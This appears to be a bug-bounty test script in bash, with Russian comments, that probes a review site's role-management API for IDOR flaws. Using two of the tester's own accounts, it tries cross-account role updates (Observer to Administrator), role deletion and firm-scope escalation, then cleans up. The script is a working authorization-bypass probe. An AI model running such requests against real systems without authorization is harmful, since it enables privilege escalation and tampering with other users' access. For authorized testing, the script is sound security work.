#!/usr/bin/env bash
# step14_role_idor.sh — Шаг 14: IDOR-write/delete на управлении ролями.
#
# Гипотезы (из бандла, ни одна не проверялась):
#   H1  add-role создаёт запись owner_id=я (даёт объект для H2/H3)
#   H2  update-role?id= — IDOR-write: чужой аккаунт меняет МОЮ роль (роль => права)
#   H3  delete-role?id= — IDOR-delete: чужой аккаунт удаляет МОЮ роль
#   H4  add-role c UserRole[firm_ids][]=<ЧУЖАЯ фирма> — валидируется ли скоуп по фирмам
#
# ВАЖНО: объект для H2/H3 создаём САМИ (роль для собственного ACC2, email из .env).
#        Существующую роль id=4160 (сторонний пользователь 44052) НЕ ТРОГАЕМ.
#
# Cleanup в trap удаляет всё созданное нами.
# Usage: bash _tools/step14_role_idor.sh -> _session/_tmp/step14_idor.txt
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh
H_BB="${BB_HEADER:-X-Bug-Bounty: Al_x_Pv}"
API="${API_BASE:-https://myreviews.dev/v1}"
OUT="_session/_tmp/step14_idor.txt"; : > "$OUT"
log(){ echo "$@" | tee -a "$OUT"; }

T1="$MR_ACC1_JWT"; T2="$MR_ACC2_JWT"
ACC2_EMAIL="${MR_ACC2_EMAIL:-}"
[ -z "$ACC2_EMAIL" ] && { log "FATAL: нет MR_ACC2_EMAIL в .env"; exit 1; }

OWN_FIRM=96978
OTHER_FIRM=97071
CREATED_IDS=""
BASELINE=""

ids_of(){
  curl -s -m 40 -H "Authorization: Bearer $1" -H "$H_BB" "$API/user/role-users" -o /tmp/ru.json
  python3 -c "
import json
try: d=json.load(open('/tmp/ru.json'))
except Exception: print(''); raise SystemExit
print(','.join(str(r.get('id')) for u in (d.get('data') or []) for r in (u.get('roles') or [])))
" 2>/dev/null
}

rows(){
  curl -s -m 40 -H "Authorization: Bearer $2" -H "$H_BB" "$API/user/role-users" -o /tmp/ru.json
  LAB="$1" python3 -c "
import json,os
lab=os.environ['LAB']
try: d=json.load(open('/tmp/ru.json'))
except Exception as e: print(f'    [{lab}] parse_error {e}'); raise SystemExit
users=d.get('data') or []
print(f'    [{lab}] пользователей с ролями: {len(users)}')
for u in users:
    for r in (u.get('roles') or []):
        print(f\"      role_id={r.get('id')} user={r.get('user_id')} owner={r.get('owner_id')} role={r.get('role_id')} firm_ids={r.get('firm_ids')} active={r.get('active')}\")
" | tee -a "$OUT"
}

add_role(){
  local tok="$1" lab="$2" rid="$3" firms="$4" uid="${5:-}"
  local url="$API/user/add-role"
  [ -n "$uid" ] && url="$url?userId=$uid"
  printf -- '  %-52s ' "$lab"
  local args=(-s -m 50 -g -H "Authorization: Bearer $tok" -H "$H_BB"
              -F "UserRole[role_id]=$rid" -F "UserRole[user_email]=$ACC2_EMAIL")
  if [ "$firms" = "null" ]; then
    args+=(-F "UserRole[firm_ids]=")
  else
    IFS=',' read -ra FS <<< "$firms"
    for f in "${FS[@]}"; do args+=(-F "UserRole[firm_ids][]=$f"); done
  fi
  curl "${args[@]}" "$url" -o /tmp/ar.json -w 'http=%{http_code} '
  python3 -c "
import json
try:
    d=json.load(open('/tmp/ar.json')); print(str(d.get('message'))[:90],'| data:',str(d.get('data'))[:120])
except Exception:
    print(open('/tmp/ar.json',encoding='utf-8',errors='replace').read()[:160])
" | tee -a "$OUT"
  sleep 1.5
}

mod_role(){
  local tok="$1" lab="$2" id="$3" nrid="$4" firms="$5" ep="$6"
  printf -- '  %-52s ' "$lab"
  local args=(-s -m 50 -g -X POST -H "Authorization: Bearer $tok" -H "$H_BB"
              -F "UserRole[role_id]=$nrid")
  if [ "$firms" = "null" ]; then
    args+=(-F "UserRole[firm_ids]=")
  else
    IFS=',' read -ra FS <<< "$firms"
    for f in "${FS[@]}"; do args+=(-F "UserRole[firm_ids][]=$f"); done
  fi
  curl "${args[@]}" "$API/user/$ep?id=$id" -o /tmp/mr.json -w 'http=%{http_code} '
  python3 -c "
import json
try:
    d=json.load(open('/tmp/mr.json')); print(str(d.get('message'))[:90],'| data:',str(d.get('data'))[:120])
except Exception:
    print(open('/tmp/mr.json',encoding='utf-8',errors='replace').read()[:160])
" | tee -a "$OUT"
  sleep 1.5
}

del_role(){
  printf -- '  %-52s ' "$2"
  curl -s -m 50 -g -X POST -H "Authorization: Bearer $1" -H "$H_BB" \
    -H "Content-Length: 0" "$API/user/delete-role?id=$3" -o /tmp/dr.json -w 'http=%{http_code} '
  python3 -c "
import json
try:
    d=json.load(open('/tmp/dr.json')); print(str(d.get('message'))[:90],'| data:',str(d.get('data'))[:120])
except Exception:
    print(open('/tmp/dr.json',encoding='utf-8',errors='replace').read()[:160])
" | tee -a "$OUT"
  sleep 1.5
}

cleanup(){
  log ""
  log "### CLEANUP $(date -Is)"
  local now; now=$(ids_of "$T1")
  log "осталось ролей у ACC1: [$now]  (базовые были: [$BASELINE])"
  for id in $(echo "$CREATED_IDS" | tr ',' ' '); do
    [ -z "$id" ] && continue
    if echo "$now" | tr ',' '\n' | grep -qx "$id"; then
      log "удаляю созданную нами роль id=$id (ACC1)"
      curl -s -m 40 -g -X POST -H "Authorization: Bearer $T1" -H "$H_BB" \
        -H "Content-Length: 0" "$API/user/delete-role?id=$id" -o /dev/null -w 'http=%{http_code}\n' | tee -a "$OUT"
      sleep 1.2
    fi
  done
  log "итог: [$(ids_of "$T1")]"
  log "=== END $(date -Is) ==="
}
trap cleanup EXIT

log "=== STEP14 ROLE IDOR $(date -Is) ==="
log "ACC1=44021 (фирмы 96978/96979/96981) · target user=ACC2 ($ACC2_EMAIL)"
log "!!! существующая роль id=4160 (сторонний user 44052) НЕ трогается"
log ""
BASELINE=$(ids_of "$T1")
log "### BASELINE ролей ACC1: [$BASELINE]"
sleep 1
rows "ACC1 baseline" "$T1"
log ""
log "### H1. add-role: своя роль для ACC2 (роль 4 Наблюдатель, фирма $OWN_FIRM)"
add_role "$T1" "add-role role=4 firm_ids=[$OWN_FIRM]" 4 "$OWN_FIRM"
sleep 1
AFTER=$(ids_of "$T1")
log "  роли после add: [$AFTER]"
NEW_IDS=$(comm -13 <(echo "$BASELINE" | tr ',' '\n' | sort -u) <(echo "$AFTER" | tr ',' '\n' | sort -u) | tr '\n' ',' | sed 's/,$//')
CREATED_IDS="$NEW_IDS"
log "  новые id: [$NEW_IDS]"
sleep 1
rows "ACC1 после add" "$T1"
if [ -z "$NEW_IDS" ]; then log "СТОП: add-role не создал запись — H2/H3 проверять не на чем"; exit 0; fi
RID=$(echo "$NEW_IDS" | cut -d, -f1)
log "  целевая роль для H2/H3: id=$RID"
log ""
log "### H2. IDOR-WRITE: ACC2 меняет МОЮ роль id=$RID (4 Наблюдатель -> 2 Администратор)"
mod_role "$T2" "ACC2 update-role id=$RID -> role 2" "$RID" 2 "$OWN_FIRM" "update-role"
rows "ACC1 после атаки H2" "$T1"
log ""
log "### H2b. откат значения (своя роль, ACC1)"
mod_role "$T1" "ACC1 update-role id=$RID -> role 4" "$RID" 4 "$OWN_FIRM" "update-role"
log ""
log "### H4. add-role с ЧУЖОЙ фирмой в firm_ids"
add_role "$T1" "add-role role=4 firm_ids=[$OTHER_FIRM] чужой" 4 "$OTHER_FIRM"
sleep 1
AFTER2=$(ids_of "$T1")
NEW2=$(comm -13 <(echo "$AFTER" | tr ',' '\n' | sort -u) <(echo "$AFTER2" | tr ',' '\n' | sort -u) | tr '\n' ',' | sed 's/,$//')
log "  новые id после H4: [$NEW2]"
if [ -n "$NEW2" ]; then
  CREATED_IDS="$CREATED_IDS,$NEW2"
  rows "ACC1 после H4" "$T1"
  printf -- '  %-52s ' "ACC1 firm/access?id=$OTHER_FIRM&level=edit"
  curl -s -m 30 -H "Authorization: Bearer $T1" -H "$H_BB" \
    "$API/firm/access?id=$OTHER_FIRM&level=edit" -o /tmp/ac.json -w 'http=%{http_code} ' | tee -a "$OUT"
  head -c 160 /tmp/ac.json | tee -a "$OUT"; echo | tee -a "$OUT"
  sleep 1.5
fi
log ""
log "### H3. IDOR-DELETE: ACC2 удаляет МОЮ роль id=$RID"
del_role "$T2" "ACC2 delete-role id=$RID" "$RID"
rows "ACC1 после атаки H3" "$T1"
NOW=$(ids_of "$T1")
log "  роли ACC1 сейчас: [$NOW]"
echo "$NOW" | tr ',' '\n' | grep -qx "$RID" && log "  ✅ роль $RID жива" || log "  ❌ роль $RID ИСЧЕЗЛА"
log ""
log "ИНТЕРПРЕТАЦИЯ: 403 = ownership есть; 200 + изменение = IDOR"
